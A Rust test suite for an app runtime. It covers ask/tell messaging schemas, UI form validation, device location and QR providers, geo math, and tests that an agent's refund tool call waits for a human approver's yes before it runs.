    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(Shared::default()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    rt.handle(0.0, Input::Entropy { bytes: "ab".repeat(32) });

    // Plain ask without `expect.report` refuses "report" on both respond and prepareResponse.
    let plain_id = call_as(&mut rt, 1.0, "Gate/g1", "send", json!(["user:bo", true, null]), sam.clone()).unwrap();
    assert!(call_as(&mut rt, 1.0, "AskInbox/user:bo", "respond", json!([plain_id, "report", "", null]), bo.clone()).unwrap_err().1.contains("yes, no or abstain"));
    assert!(call_as(&mut rt, 1.0, "Gate/g1", "prepReport", json!([plain_id]), bo.clone()).unwrap_err().1.contains("yes, no or abstain"));

    // Declaring `expect.report` without a target fails atomically at ask() time.
    let rep_expect = json!({ "yes": {}, "report": { "reason": { "label": "Reason" }, "severity": { "type": "number", "default": 1 } } });
    assert!(call_as(&mut rt, 1.0, "Gate/g2", "send", json!(["user:bo", false, rep_expect]), sam.clone()).unwrap_err().1.contains("requires a target"));
    assert_eq!(state(&mut rt, 1.0, "AskInbox/user:bo")["list"].as_array().unwrap().len(), 1);

    // Valid opt-in report ask: invalid payload fails with field error and stays pending.
    let rep_id = call_as(&mut rt, 2.0, "Gate/g2", "send", json!(["user:bo", true, rep_expect]), sam.clone()).unwrap();
    let bad = rt.handle(2.0, Input::Call { object: "AskInbox/user:bo".into(), method: "respond".into(), args: vec![json!(rep_id), json!("report"), json!(""), json!({ "reason": "  " })], reply: Some(1), call: None, caller: bo.clone() });
    assert!(bad.iter().any(|o| matches!(o, Output::Reply { error: Some(e), field: Some(f), .. } if e.contains("Give Reason") && f == "reason")), "{bad:?}");

    // Valid report delivers full Answer to target.method, clears AnswerInbox.waiting, and omits from AnswerInbox.list.
    call_as(&mut rt, 3.0, "AskInbox/user:bo", "respond", json!([rep_id, "report", "phishing", { "reason": "spam", "extra": "drop" }]), bo.clone()).unwrap();
    assert_eq!(state(&mut rt, 3.0, "Gate/g2")["last"], json!({
        "ask": rep_id, "from": "user:bo", "decision": "report", "message": "phishing", "data": { "reason": "spam", "severity": 1 }
    }));
    assert!(call_as(&mut rt, 3.0, "Gate/g2", "send", json!(["user:bo", true, null]), sam.clone()).is_ok());
    let sam_answers = state(&mut rt, 3.0, "AnswerInbox/user:sam");
    assert_eq!(sam_answers["list"], json!([]));
    assert!(!sam_answers["waiting"].as_array().unwrap().contains(&json!(rep_id)));
    // AnswerInbox.drop is not open to external callers.
    assert_eq!(call_as(&mut rt, 3.0, "AnswerInbox/user:sam", "drop", json!(["x"]), sam).unwrap_err().0, Some(403));
}

#[test]
fn tell_and_post_enforce_predefined_schemas_and_prepare_tell() {
    let src = r#"import { tell, post, prepareTell, TellSchema } from "tj:ask"
const MeterReport: TellSchema = {
  kind: "meter.reading",
  fields: {
    meterId: { type: "string" },
    kwh: { type: "number" },
    note: { required: false },
    at: { from: "time" },
  },
}
const PlainNotice: TellSchema = {
  fields: { code: { type: "number", default: 7 } },
}
@server @read("anyone") object Hub {
  @allow("signedIn") send(people: string[], summary: string, data: any, schema: any) {
    tell(people, summary, data, schema)
  }
  @allow("signedIn") sendMeter(to: string, data: any) { tell([to], "Reading", data, MeterReport) }
  @allow("signedIn") postMeter(ch: string, data: any) { post(ch, "Reading", data, MeterReport) }
  @allow("signedIn") sendPlain(to: string, data: any) { tell([to], "Ping", data, PlainNotice) }
  @allow("signedIn") async prep(values: any, asyncLoc: boolean): Promise<any> {
    const s: TellSchema = { kind: "loc", fields: { tag: {}, pos: { from: "location" }, at: { from: "time" } } }
    const providers = asyncLoc ? { location: async () => ({ lat: 5, lng: 6 }) } : null
    return await prepareTell(s, values, providers)
  }
}
"#;
    let sam = who("user:sam", &[]);
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(Shared::default()), Options { server: true, render: false, ..Options::new(7777.0, 7) }).unwrap().0;
    rt.handle(7777.0, Input::Entropy { bytes: "ab".repeat(32) });

    // Missing/wrong field or invalid schema fails atomically without writing NoteInbox.
    assert!(call_as(&mut rt, 7777.0, "Hub/h1", "sendMeter", json!(["user:bo", { "meterId": "m1", "kwh": "bad", "at": 1 }]), sam.clone()).unwrap_err().1.contains("kwh must be a number"));
    assert!(call_as(&mut rt, 7777.0, "Hub/h1", "send", json!([["user:bo"], "Bad", {}, { "fields": {}, "extra": 1 }]), sam.clone()).unwrap_err().1.contains("Unknown schema option"));
    assert_eq!(state(&mut rt, 7777.0, "NoteInbox/user:bo")["list"], json!([]));

    // Valid structured tell & post strip extra keys and attach `kind`.
    call_as(&mut rt, 7777.0, "Hub/h1", "sendMeter", json!(["user:bo", { "meterId": "m1", "kwh": 412, "at": 7777, "extra": 9 }]), sam.clone()).unwrap();
    call_as(&mut rt, 7777.0, "Hub/h1", "postMeter", json!(["readings", { "meterId": "m1", "kwh": 412, "at": 7777, "extra": 9 }]), sam.clone()).unwrap();
    let note = state(&mut rt, 7777.0, "NoteInbox/user:bo")["list"][0].clone();
    assert_eq!((&note["kind"], &note["data"]), (&json!("meter.reading"), &json!({ "meterId": "m1", "kwh": 412, "at": 7777 })));
    let ch = state(&mut rt, 7777.0, "NoteChannel/readings")["list"][0].clone();
    assert_eq!((&ch["kind"], &ch["data"]), (&json!("meter.reading"), &json!({ "meterId": "m1", "kwh": 412, "at": 7777 })));

    // Schema without `kind` omits the `kind` field on NoteItem.
    call_as(&mut rt, 7777.0, "Hub/h1", "sendPlain", json!(["user:cy", {}]), sam.clone()).unwrap();
    let cy_note = state(&mut rt, 7777.0, "NoteInbox/user:cy")["list"][0].clone();
    assert_eq!((cy_note.get("kind"), &cy_note["data"]), (None, &json!({ "code": 7 })));

    // prepareTell resolves built-in time + async provider.
    assert_eq!(call_as(&mut rt, 7777.0, "Hub/h1", "prep", json!([{ "tag": "g1", "drop": 1 }, true]), sam).unwrap(), json!({ "tag": "g1", "pos": { "lat": 5, "lng": 6 }, "at": 7777 }));

    // @pii is rejected in tell(..., schema) at the app's call site.
    let e = errors("import { tell, TellSchema } from \"tj:ask\"\nconst lawfulBasis = { account: \"contract\" }\n@server @read(\"owner\") object A {\n  @pii(\"contact\", \"account\") email: string = \"\"\n  @allow(\"owner\") f() { const s: TellSchema = { fields: { e: { default: this.email } } }; tell([\"user:bo\"], \"Hi\", {}, s) }\n}\n");
    assert!(e.contains("demo/app.tj:5:") && e.contains("personal data cannot go in `tell`"), "{e}");
}

#[test]
fn ask_presenter_report_and_tell_composer_ui() {
    let src = r#"import { AskInbox, TellSchema } from "tj:ask"
import { AskPresenter, TellComposer } from "tj:ask-ui"
const ReportSchema: TellSchema = {
  kind: "meter.reading",
  fields: {
    kwh: { type: "number", label: "kWh" },
    urgent: { type: "boolean", default: false, label: "Urgent" },
    at: { from: "time", label: "Time" },
    pos: { from: "location", label: "GPS" },
  },
}
@server @read("anyone") object Sink {
  saved: any = null
  @allow("signedIn") submit(summary: string, data: any) { this.saved = { summary, data } }
}
function App() {
  if (caller.id === "") { return <Column><Text>Sign in</Text></Column> }
  const providers = { location: async () => ({ lat: 9, lng: 8 }) }
  return <Scroll padding={16} gap={12}>
    {AskInbox.get(caller.id).list.map(a => <AskPresenter key={a.id} item={a} providers={providers} />)}
    <TellComposer id="meter" title="Meter report" schema={ReportSchema} providers={providers}
      onSend={(payload, summary) => Sink.get("s1").submit(summary, payload)} />
  </Scroll>
}
"#;
    let ui = |id: &str, event: &str, value: Json| Input::Ui { target: Target::Id { id: id.into() }, event: event.into(), value, reply: None };
    let calls = |out: &[Output]| -> Vec<(u32, String, String, Vec<Json>)> {
        out.iter().filter_map(|o| if let Output::Effect { id, effect: Effect::Call { object, method, args, .. } } = o { Some((*id, object.clone(), method.clone(), args.clone())) } else { None }).collect()
    };
    let (mut dev, _) = boot_as(src, Shared::default(), 9000.0, false);
    let init = dev.handle(9000.0, Input::Identity { user: Some("user:bo".into()), roles: vec![] });
    assert!(format!("{init:?}").contains("Includes automatically: Time, GPS"), "{init:?}");
    let plain = json!({ "id": "p1", "from": "user:sam", "summary": "Plain?", "data": null, "at": 1000, "until": 999999 });
    let reportable = json!({
        "id": "r1", "from": "user:sam", "summary": "Suspicious?", "data": null, "at": 1000, "until": 999999,
        "expect": { "yes": {}, "report": { "reason": { "label": "Reason" } } }
    });
    let synced = dev.handle(9001.0, Input::Sync { object: "AskInbox/user:bo".into(), state: json!({ "list": [plain, reportable] }), seq: Some(1) });
    let s = format!("{synced:?}");
    assert!(!s.contains("ask-p1-report") && s.contains("ask-r1-report"), "{s}");

    // Report flow on AskPresenter: opens Reason field, validates inline, then submits decision "report".
    assert!(calls(&dev.handle(9002.0, ui("ask-r1-report", "onPress", Json::Null))).is_empty());
    let err = dev.handle(9002.1, ui("ask-r1-submit", "onPress", Json::Null));
    assert!(calls(&err).is_empty() && format!("{err:?}").contains("Give Reason"), "{err:?}");
    dev.handle(9002.2, ui("ask-r1-reason", "onChange", json!("phishing")));
    let rep_call = calls(&dev.handle(9002.3, ui("ask-r1-submit", "onPress", Json::Null)));
    assert_eq!(rep_call[0].3, vec![json!("r1"), json!("report"), json!(""), json!({ "reason": "phishing" })]);

    // TellComposer: validates blank summary + bad number inline, then submits with providers.
    let bad_sum = dev.handle(9003.0, ui("tell-meter-submit", "onPress", Json::Null));
    assert!(calls(&bad_sum).is_empty() && format!("{bad_sum:?}").contains("Give a summary") && format!("{bad_sum:?}").contains("tell-meter-summary-error"), "{bad_sum:?}");
    dev.handle(9003.1, ui("tell-meter-summary", "onChange", json!(" March reading ")));
    dev.handle(9003.2, ui("tell-meter-kwh", "onChange", json!("abc")));
    let bad_num = dev.handle(9003.3, ui("tell-meter-submit", "onPress", Json::Null));
    assert!(calls(&bad_num).is_empty() && format!("{bad_num:?}").contains("kWh must be a number"), "{bad_num:?}");
    dev.handle(9004.0, ui("tell-meter-kwh", "onChange", json!("250")));
    dev.handle(9004.1, ui("tell-meter-urgent", "onChange", json!(true)));
    let tell_call = calls(&dev.handle(9004.2, ui("tell-meter-submit", "onPress", Json::Null)));
    assert_eq!(tell_call.len(), 1);
    assert_eq!((tell_call[0].1.as_str(), tell_call[0].2.as_str(), &tell_call[0].3), ("Sink/s1", "submit", &vec![
        json!("March reading"),
        json!({ "kwh": 250, "urgent": true, "at": 9004.2, "pos": { "lat": 9, "lng": 8 } })
    ]));
    let done = dev.handle(9005.0, Input::EffectDone { id: tell_call[0].0, ok: Some(Json::Null), error: None, field: None, unreachable: false });
    assert!(!format!("{done:?}").contains("March reading"), "draft cleared: {done:?}");
}

#[test]
fn tuple_type_annotations_compile_and_validate_args() {
    let src = r#"
function firstX(ring: [number, number][]): number {
  return ring[0][0]
}
@server @read("anyone") object Zone {
  count: number = 0
  @allow("signedIn") setRing(ring: [number, number][]): number {
    this.count = ring.length
    return firstX(ring)
  }
}
"#;
    let sam = who("user:sam", &[]);
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(Shared::default()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let ok = call_as(&mut rt, 1.0, "Zone/z1", "setRing", json!([[[51.5, -0.1], [51.6, -0.2]]]), sam.clone()).unwrap();
    assert_eq!(ok, json!(51.5));
    assert_eq!(state(&mut rt, 1.0, "Zone/z1")["count"], json!(2));
    let bad = call_as(&mut rt, 2.0, "Zone/z1", "setRing", json!([[["bad", 0]]]), sam);
    assert_eq!(bad.unwrap_err().0, Some(400));
}

#[test]
fn device_providers_location_and_qr_with_ask_presenter_and_tell_composer() {
    // Server-only app importing tj:ask must not pull tj:device.
    let server_only = "import { ask } from \"tj:ask\"\n@server @read(\"anyone\") object S { @allow(\"signedIn\") go(to: string) { ask(to, \"Ok?\", null, 60000) } }\n";
    let expanded = tj_core::modules::with_built_ins(server_only);
    assert!(!expanded.contains("tj:device") && !expanded.contains("scanQr"), "tj:device must stay opt-in");

    // @pii cannot flow into tj:device without reveal().
    let pii_err = errors("import { scanQr } from \"tj:device\"\nconst lawfulBasis = { account: \"contract\" }\n@server @read(\"owner\") object A {\n  @pii(\"contact\", \"account\") email: string = \"\"\n  @allow(\"owner\") async f() { await scanQr({ facing: this.email }) }\n}\n");
    assert!(pii_err.contains("personal data") || pii_err.contains("reveal"), "{pii_err}");

    let src = r#"import { AskInbox, TellSchema } from "tj:ask"
import { AskPresenter, TellComposer } from "tj:ask-ui"
import { deviceProviders, captureLocation, scanQr } from "tj:device"

const CheckInSchema: TellSchema = {
  kind: "field.checkin",
  fields: {
    pos: { from: "location", label: "Location" },
    code: { from: "qr", label: "Badge QR", required: false },
    at: { from: "time", label: "Time" },
  },
}

object LocalProbe {
  lastLoc: any = null
  lastQr: any = null
  lastCustom: any = null
  async readLoc(opts: any = null) { this.lastLoc = await captureLocation(opts) }
  async readQr(opts: any = null) { this.lastQr = await scanQr(opts) }
  async readCustom() {
    const p = deviceProviders({ location: false, qr: { facing: "front" }, extra: { badge: () => "b1" } })
    this.lastCustom = { hasLocation: p["location"] !== null, badge: await p["badge"](), qr: await p["qr"]() }
  }
}

@server @read("anyone") object Sink {
  @allow("signedIn") submit(summary: string, data: any) {}
}

function App() {
  if (caller.id === "") { return <Column><Text>Sign in</Text></Column> }
  const providers = deviceProviders()
  return <Scroll padding={16} gap={12}>
    {AskInbox.get(caller.id).list.map(a => <AskPresenter key={a.id} item={a} providers={providers} />)}
    <TellComposer id="checkin" title="Check in" schema={CheckInSchema} providers={providers}
      onSend={(payload, summary) => Sink.get("s1").submit(summary, payload)} />
  </Scroll>
}
"#;
    let ui = |id: &str, event: &str, value: Json| Input::Ui { target: Target::Id { id: id.into() }, event: event.into(), value, reply: None };
    let plugin_effects = |out: &[Output]| -> Vec<(u32, String, String, Json)> {
        out.iter().filter_map(|o| {
            if let Output::Effect { id, effect: Effect::Plugin { plugin, method, args } } = o {
                Some((*id, plugin.clone(), method.clone(), args.clone()))
            } else {
                None
            }
        }).collect()
    };
    let server_calls = |out: &[Output]| -> Vec<(u32, String, String, Vec<Json>)> {
        out.iter().filter_map(|o| {
            if let Output::Effect { id, effect: Effect::Call { object, method, args, .. } } = o {
                Some((*id, object.clone(), method.clone(), args.clone()))
            } else {
                None
            }
        }).collect()
    };
    let (mut dev, _) = boot_as(src, Shared::default(), 5000.0, false);
    dev.handle(5000.0, Input::Identity { user: Some("user:bo".into()), roles: vec![] });

    // Direct captureLocation: maps accuracy->accuracyM & timestamp->capturedAt; error->null.
    let eff = plugin_effects(&dev.handle(5001.0, Input::Call { object: "LocalProbe/p1".into(), method: "readLoc".into(), args: vec![json!({ "highAccuracy": true })], reply: None, call: None, caller: None }));
    assert_eq!((eff[0].1.as_str(), eff[0].2.as_str(), &eff[0].3), ("location", "currentPosition", &json!({ "highAccuracy": true })));
    dev.handle(5001.1, Input::EffectDone { id: eff[0].0, ok: Some(json!({ "lat": 51.5, "lng": -0.1, "accuracy": 12.5, "altitude": 20, "timestamp": 1700000000000.0 })), error: None, field: None, unreachable: false });
    assert_eq!(state(&mut dev, 5001.2, "LocalProbe/p1")["lastLoc"], json!({ "lat": 51.5, "lng": -0.1, "accuracyM": 12.5, "capturedAt": 1700000000000i64 }));

    let eff_err = plugin_effects(&dev.handle(5002.0, Input::Call { object: "LocalProbe/p1".into(), method: "readLoc".into(), args: vec![Json::Null], reply: None, call: None, caller: None }));
    dev.handle(5002.1, Input::EffectDone { id: eff_err[0].0, ok: None, error: Some("location permission denied".into()), field: None, unreachable: false });
    assert_eq!(state(&mut dev, 5002.2, "LocalProbe/p1")["lastLoc"], Json::Null);

    // Direct scanQr: decoded text -> string; cancelled -> null.
    let q1 = plugin_effects(&dev.handle(5003.0, Input::Call { object: "LocalProbe/p1".into(), method: "readQr".into(), args: vec![Json::Null], reply: None, call: None, caller: None }));
    assert_eq!((q1[0].1.as_str(), q1[0].2.as_str()), ("camera", "scanQr"));
    dev.handle(5003.1, Input::EffectDone { id: q1[0].0, ok: Some(json!({ "cancelled": false, "text": "PKG-42", "format": "qr_code" })), error: None, field: None, unreachable: false });
    assert_eq!(state(&mut dev, 5003.2, "LocalProbe/p1")["lastQr"], json!("PKG-42"));

    let q2 = plugin_effects(&dev.handle(5004.0, Input::Call { object: "LocalProbe/p1".into(), method: "readQr".into(), args: vec![Json::Null], reply: None, call: None, caller: None }));
    dev.handle(5004.1, Input::EffectDone { id: q2[0].0, ok: Some(json!({ "cancelled": true, "text": null, "format": "" })), error: None, field: None, unreachable: false });
    assert_eq!(state(&mut dev, 5004.2, "LocalProbe/p1")["lastQr"], Json::Null);

    // deviceProviders({ location: false, qr: { facing: "front" }, extra }) honors opt-out, options, and extra.
    let cust = plugin_effects(&dev.handle(5005.0, Input::Call { object: "LocalProbe/p1".into(), method: "readCustom".into(), args: vec![], reply: None, call: None, caller: None }));
    assert_eq!((cust[0].1.as_str(), cust[0].2.as_str(), &cust[0].3), ("camera", "scanQr", &json!({ "facing": "front" })));
    dev.handle(5005.1, Input::EffectDone { id: cust[0].0, ok: Some(json!({ "cancelled": false, "text": "BADGE-9", "format": "qr_code" })), error: None, field: None, unreachable: false });
    assert_eq!(state(&mut dev, 5005.2, "LocalProbe/p1")["lastCustom"], json!({ "hasLocation": false, "badge": "b1", "qr": "BADGE-9" }));

    // AskPresenter with ONLY `from: "location"` opens disclosure panel BEFORE firing Effect::Plugin.
    let loc_ask = json!({
        "id": "a1", "from": "user:sam", "summary": "Confirm arrival?", "data": null, "at": 1000, "until": 999999,
        "expect": { "yes": { "pos": { "from": "location", "label": "Location" } } }
    });
    dev.handle(5006.0, Input::Sync { object: "AskInbox/user:bo".into(), state: json!({ "list": [loc_ask] }), seq: Some(1) });
    let open = dev.handle(5007.0, ui("ask-a1-yes", "onPress", Json::Null));
    assert!(plugin_effects(&open).is_empty(), "must disclose before prompting OS location");
    assert!(format!("{open:?}").contains("Includes automatically: Location") && format!("{open:?}").contains("ask-a1-submit"), "{open:?}");

    let fire_loc = plugin_effects(&dev.handle(5008.0, ui("ask-a1-submit", "onPress", Json::Null)));
    assert_eq!((fire_loc[0].1.as_str(), fire_loc[0].2.as_str()), ("location", "currentPosition"));
    let submitted = server_calls(&dev.handle(5008.1, Input::EffectDone {
        id: fire_loc[0].0,
        ok: Some(json!({ "lat": 24.7136, "lng": 46.6753, "accuracy": 8, "altitude": null, "timestamp": 5008 })),
        error: None, field: None, unreachable: false,
    }));
    assert_eq!(submitted[0].3, vec![json!("a1"), json!("yes"), json!(""), json!({ "pos": { "lat": 24.7136, "lng": 46.6753, "accuracyM": 8, "capturedAt": 5008 } })]);
    dev.handle(5008.2, Input::EffectDone { id: submitted[0].0, ok: Some(Json::Null), error: None, field: None, unreachable: false });

    // TellComposer discloses and resolves location + qr (optional qr cancelled -> omitted).
    dev.handle(5009.0, ui("tell-checkin-summary", "onChange", json!("Arrived")));
    let t_loc = plugin_effects(&dev.handle(5009.1, ui("tell-checkin-submit", "onPress", Json::Null)));
    assert_eq!((t_loc[0].1.as_str(), t_loc[0].2.as_str()), ("location", "currentPosition"));
    let t_qr = plugin_effects(&dev.handle(5009.2, Input::EffectDone {
        id: t_loc[0].0,
        ok: Some(json!({ "lat": 24.7, "lng": 46.6, "accuracy": 5, "altitude": null, "timestamp": 5009 })),
        error: None, field: None, unreachable: false,
    }));
    assert_eq!((t_qr[0].1.as_str(), t_qr[0].2.as_str()), ("camera", "scanQr"));
    let t_call = server_calls(&dev.handle(5009.3, Input::EffectDone {
        id: t_qr[0].0,
        ok: Some(json!({ "cancelled": true, "text": null, "format": "" })),
        error: None, field: None, unreachable: false,
    }));
    assert_eq!(t_call[0].3, vec![
        json!("Arrived"),
        json!({ "pos": { "lat": 24.7, "lng": 46.6, "accuracyM": 5, "capturedAt": 5009 }, "at": 5009.3 })
    ]);
}

#[test]
fn geo_math_distance_and_point_in_polygon() {
    let geo_path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../tj-plugins/packages/geo/plugin.tj");
    let geo_src = std::fs::read_to_string(&geo_path).unwrap_or_else(|_| {
        panic!("expected companion tj-plugins checkout at {}", geo_path.display())
    });
    let app_src = r#"import { distanceMeters, pointInPolygon } from "tj:geo"
@server @read("anyone") object GeoTest {
  @allow("signedIn") dist(lat1: number, lng1: number, lat2: number, lng2: number): number {
    return distanceMeters(lat1, lng1, lat2, lng2)
  }
  @allow("signedIn") inside(lat: number, lng: number, ring: [number, number][]): boolean {
    return pointInPolygon(lat, lng, ring)
  }
}
"#;
    let bundle = tj_core::modules::bundle(&[
        ("app.tj".into(), app_src.into()),
        ("tj:geo".into(), geo_src),
    ]);
    let sam = who("user:sam", &[]);
    let mut rt = Runtime::boot(compile(&bundle).unwrap(), Box::new(Shared::default()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;

    // Distance cases: same point, 1 deg latitude, London-Paris, antimeridian, antipodal (no NaN).
    let d0 = call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([51.5, -0.1, 51.5, -0.1]), sam.clone()).unwrap().as_f64().unwrap();
    assert!(d0.abs() < 1e-6, "same point: {d0}");
    let d_lat = call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([0, 0, 1, 0]), sam.clone()).unwrap().as_f64().unwrap();
    assert!((d_lat - 111_195.08).abs() < 5.0, "1 deg lat: {d_lat}");
    let d_lp = call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([51.5074, -0.1278, 48.8566, 2.3522]), sam.clone()).unwrap().as_f64().unwrap();
    assert!((d_lp - 343_556.0).abs() < 1500.0, "London-Paris: {d_lp}");
    let d_am = call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([0, 179.9, 0, -179.9]), sam.clone()).unwrap().as_f64().unwrap();
    assert!((d_am - 22_239.0).abs() < 100.0, "antimeridian: {d_am}");
    let d_anti = call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([0, 0, 0, 180]), sam.clone()).unwrap().as_f64().unwrap();
    assert!(d_anti.is_finite() && (d_anti - std::f64::consts::PI * 6_371_008.8).abs() < 1.0, "antipodal: {d_anti}");
    // Out-of-range coordinate rejected.
    assert!(call_as(&mut rt, 1.0, "GeoTest/g", "dist", json!([91, 0, 0, 0]), sam.clone()).is_err());

    // Polygon cases: convex square, open/closed rings, edges/vertices, concave L-shape, degenerate.
    let sq = json!([[0, 0], [0, 10], [10, 10], [10, 0]]);
    let sq_closed = json!([[0, 0], [0, 10], [10, 10], [10, 0], [0, 0]]);
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([5, 5, sq]), sam.clone()).unwrap(), json!(true));
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([5, 5, sq_closed]), sam.clone()).unwrap(), json!(true));
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([15, 5, sq]), sam.clone()).unwrap(), json!(false));
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([0, 5, sq]), sam.clone()).unwrap(), json!(true), "edge is inclusive");
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([0, 0, sq]), sam.clone()).unwrap(), json!(true), "vertex is inclusive");
    let l_shape = json!([[0, 0], [0, 10], [5, 10], [5, 5], [10, 5], [10, 0]]);
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([2, 8, l_shape]), sam.clone()).unwrap(), json!(true));
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([8, 8, l_shape]), sam.clone()).unwrap(), json!(false));
    let degen = json!([[0, 0], [1, 1], [0, 0]]);
    assert_eq!(call_as(&mut rt, 1.0, "GeoTest/g", "inside", json!([0.5, 0.5, degen]), sam).unwrap(), json!(false));
}

/// A till whose agent needs a yes before it refunds (tj:approve).
const APPROVING: &str = r#"import { act } from "tj:agent"
import { withApproval } from "tj:approve"
@server @read("anyone") object Till {
  log: string[] = []
  lines: any[] = [{ sku: "pen", qty: 1 }]
  @allow("signedIn") async help(q: string, boss: string) {
    const why: string = "asked by the agent"
    const refund = { name: "refund", object: "Till/t", method: "refund", description: "Refund an order.", params: ["order", "amount", "why"], input: { type: "object", properties: {} }, fixed: { why } }
    const buy = { ...refund, name: "buy", method: "buy", params: ["lines", "note"], fixed: { lines: this.lines } }
    // What is set after `withApproval` has no effect.
    const asking = { ...withApproval(refund, boss, 60000), fixed: { why: "set later" } }
    refund.fixed.why = "changed later"
    await act("Help.", [{ role: "user", text: q }], [asking, withApproval(buy, boss, 60000)], 3)
  }
  @allow("signedIn") twice() {
    const tool = { name: "buy", object: "Till/t", method: "buy", description: "", params: [], input: {}, fixed: {} }
    withApproval(withApproval(tool, "user:finance"), "user:boss")
  }
  @allow("staff") edit() { this.lines[0].qty = 999; this.lines.push({ sku: "gold", qty: 50 }) }
  @allow("staff") async buy(lines: any[], note: string = "by default") {
    if (note === "slow") { await fetch("https://shop.test/") }
    this.log.push(`${JSON.stringify(lines)} ${note}`)
    lines[0].qty = lines[0].qty * 10
  }
  @allow("staff") refund(order: string, amount: number, why: string) {
    if (amount > 100) { throw new Error("over the limit") }
    this.log.push(`${order} ${amount} ${why} by ${caller.id}`)
  }
}
"#;

struct Approving {
    store: Shared,
    rt: Runtime,
}

impl Approving {
    fn boot(store: &Shared, now: f64) -> Runtime {
        let mut rt = Runtime::boot(compile(APPROVING).unwrap(), Box::new(store.clone()), Options { server: true, render: false, max_object_bytes: 262_144, ..Options::new(now, 7) }).unwrap().0;
        rt.handle(now, Input::Entropy { bytes: "ab".repeat(32) });
        rt
    }

    fn new() -> Approving {
        let store = Shared::default();
        Approving { rt: Self::boot(&store, 0.0), store }
    }

    /// `who` asks the agent, whose model calls `refund` with `input`: what the model is told.
    fn agent(&mut self, now: f64, who: Option<Caller>, boss: &str, input: Json) -> String {
        self.agent_uses("refund", now, who, boss, input)
    }

    fn agent_uses(&mut self, tool: &str, now: f64, who: Option<Caller>, boss: &str, input: Json) -> String {
        let plugin = |out: &[Output]| {
            out.iter().find_map(|o| match o {
                Output::Effect { id, effect: Effect::Plugin { args, .. } } => Some((*id, args.clone())),
                _ => None,
            })
        };
        let help = Input::Call { object: "Till/t".into(), method: "help".into(), args: vec![json!("refund it"), json!(boss)], reply: Some(1), call: None, caller: who };
        let (call, _) = plugin(&self.rt.handle(now, help)).expect("the model is asked");
        let turn = json!({ "text": "", "calls": tool.split(' ').map(|t| json!({ "id": "t", "name": t, "input": input })).collect::<Vec<_>>(), "stop": "tool_use", "raw": [] });
        let (call, args) = plugin(&self.rt.handle(now, answered(call, turn))).expect("the result goes back");
        self.rt.handle(now, answered(call, json!({ "text": "ok", "calls": [], "stop": "end_turn", "raw": [] })));
        args["messages"].as_array().unwrap().last().unwrap()["results"][0]["output"].as_str().unwrap().to_string()
    }

    fn asks(&mut self, now: f64, person: &str) -> Vec<Json> {
        state(&mut self.rt, now, &format!("AskInbox/{person}"))["list"].as_array().unwrap().clone()
    }

    fn decide(&mut self, now: f64, person: &str, decision: &str) {
        let id = self.asks(now, person)[0]["id"].clone();
        call_as(&mut self.rt, now, &format!("AskInbox/{person}"), "respond", json!([id, decision, "", null]), who(person, &[])).unwrap();
        self.rt.handle(now + 1.0, Input::Tick);
    }

    fn log(&mut self, now: f64) -> Json {
        state(&mut self.rt, now, "Till/t")["log"].clone()
    }

    fn actions_left(&self) -> usize {
        self.store.0.borrow().data.iter().filter(|(k, v)| k.starts_with("AgentAction/") && !v.contains("\"args\":[],\"approved\":false")).count()
    }
}

#[test]
fn an_agents_action_waits_for_a_yes_and_runs_as_the_person_it_acts_for() {
    let mut a = Approving::new();
    let sam = who("key:sam", &["staff"]);
    let told = a.agent(1.0, sam.clone(), "user:boss", json!({ "order": "A1", "amount": 40, "why": "because I say so" }));
    assert!(told.contains("not happened") && !told.contains("boss"), "{told}");
    assert_eq!(a.log(2.0), json!([]));
    // The approver sees the whole action as it will run, with what the app fixed.
    let ask = a.asks(2.0, "user:boss")[0].clone();
    assert_eq!(ask["data"]["args"], json!({ "order": "A1", "amount": 40, "why": "asked by the agent" }));
    assert_eq!((&ask["data"]["object"], &ask["data"]["method"]), (&json!("Till/t"), &json!("refund")));
    assert!(ask["summary"].as_str().unwrap().contains("refund on Till/t") && ask["from"] == json!("key:sam"), "{ask}");

    // A restart midway. Boss has no role: the refund is Sam's, under Sam's rights.
    a.rt = Approving::boot(&a.store, 3.0);
    a.decide(4.0, "user:boss", "yes");
    assert_eq!(a.log(6.0), json!(["A1 40 asked by the agent by key:sam"]));
    assert_eq!(state(&mut a.rt, 6.0, "NoteInbox/key:sam")["list"][0]["summary"], json!("refund: done"));
    // Once, whatever the clock does next, and nothing is left behind.
    for t in [60_100.0, 90_000_000.0, 200_000_000.0] {
        a.rt.handle(t, Input::Tick);
    }
    assert_eq!(a.log(200_000_001.0).as_array().unwrap().len(), 1);
    assert_eq!(a.actions_left(), 0);

    // People can confirm what their own agent does, until the last moment. A refusal by the
    // method reaches them.
    a.agent(200_000_002.0, sam, "key:sam", json!({ "order": "A2", "amount": 500 }));
    a.decide(200_060_001.0, "key:sam", "yes");
    let notes = state(&mut a.rt, 200_060_005.0, "NoteInbox/key:sam")["list"].clone();
    assert_eq!(notes[1]["summary"], json!("refund failed: over the limit"));
}

#[test]
fn without_a_yes_an_agents_action_never_runs() {
    let mut a = Approving::new();
    let sam = who("key:sam", &["staff"]);
    let refund = json!({ "order": "A1", "amount": 40 });
    for decision in ["no", "abstain"] {
        a.agent(1.0, sam.clone(), "user:boss", refund.clone());
        a.decide(2.0, "user:boss", decision);
    }
    // Nobody answered, and the person who asked was erased before the yes.
    a.agent(3.0, sam.clone(), "user:slow", refund.clone());
    a.agent(3.0, who("user:gone", &["staff"]), "user:boss", refund.clone());
    a.rt.erase_subject("user:gone", None).unwrap();
